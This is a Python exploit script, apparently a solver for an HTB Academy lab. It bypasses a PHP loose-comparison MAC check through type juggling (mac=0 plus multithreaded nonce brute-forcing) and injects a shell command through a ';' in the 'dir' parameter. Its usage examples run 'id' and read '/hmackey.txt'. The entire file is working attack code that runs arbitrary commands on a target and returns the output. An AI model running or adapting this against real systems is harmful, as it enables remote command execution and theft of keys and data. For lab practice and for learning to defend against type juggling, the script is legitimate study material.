#!/usr/bin/env python3
"""
PHP type-juggling + command-injection solver.

Target pattern: a `/dir.php` endpoint that guards a `shell_exec` behind a
loose (`==`) MAC comparison. The MAC is truncated to 10 hex chars, so a MAC of
the form `0e<digits>` is numerically equal to 0. By sending `mac=0` and
brute-forcing the client-controlled `nonce`, we eventually make the server
compute a `0e...` MAC, passing the check and executing the injected command.

Usage:
    python3 solver.py -u http://TARGET:PORT/dir.php -c <PHPSESSID> "id"
    python3 solver.py -u http://TARGET:PORT/dir.php -c <PHPSESSID> "cat /hmackey.txt"

Educational use only, against systems you are authorised to test
(e.g. HTB Academy lab instances).
"""
import argparse
import html
import re
import sys
from concurrent.futures import ThreadPoolExecutor, as_completed
from threading import Event

import requests


def strip_html(text: str) -> str:
    text = re.sub(r"<br\s*/?>", "\n", text)
    text = re.sub(r"<[^>]+>", "", text)
    return html.unescape(text).strip()


def main() -> int:
    parser = argparse.ArgumentParser(description="PHP type-juggling MAC bypass + command injection")
    parser.add_argument("command", help="Shell command to run on the target, e.g. 'id'")
    parser.add_argument("-u", "--url", required=True, help="Full URL to dir.php, e.g. http://host:port/dir.php")
    parser.add_argument("-c", "--cookie", required=True, help="PHPSESSID cookie value")
    parser.add_argument("-d", "--base-dir", default="/tmp", help="Directory prefix before the ';' (default: /tmp)")
    parser.add_argument("-t", "--threads", type=int, default=20, help="Concurrent requests (default: 20)")
    parser.add_argument("-n", "--max-nonce", type=int, default=300000, help="Max nonces to try (default: 300000)")
    args = parser.parse_args()

    inject_dir = f"{args.base_dir}; {args.command}"
    found = Event()

    session = requests.Session()
    session.cookies.update({"PHPSESSID": args.cookie})

    def try_nonce(nonce: int):
        if found.is_set():
            return None
        r = session.get(
            args.url,
            params={"dir": inject_dir, "nonce": nonce, "mac": "0"},
            timeout=10,
            allow_redirects=False,
        )
        # Session dead / not logged in -> stop and warn
        if r.status_code in (301, 302) or "Welcome" not in r.text:
            found.set()
            return ("SESSION", r)
        # MAC check passed (no error) -> this nonce works
        if "Invalid MAC" not in r.text:
            found.set()
            return (nonce, r)
        return None

    print(f"[*] Brute-forcing nonce for dir: {inject_dir!r}")
    with ThreadPoolExecutor(args.threads) as pool:
        futures = [pool.submit(try_nonce, n) for n in range(args.max_nonce)]
        for i, fut in enumerate(as_completed(futures), 1):
            result = fut.result()
            if result:
                nonce, r = result
                if nonce == "SESSION":
                    print("[!] Session expired / not logged in - update the PHPSESSID cookie", file=sys.stderr)
                    return 1
                print(f"[+] Valid nonce: {nonce}")
                print(f"[+] URL: {r.url}\n")
                print(strip_html(r.text))
                return 0
            if i % 2000 == 0:
                print(f"[*] {i} tried...", flush=True)

    print("[!] No valid nonce found within the limit - run again (it is probabilistic)", file=sys.stderr)
    return 1


if __name__ == "__main__":
    sys.exit(main())
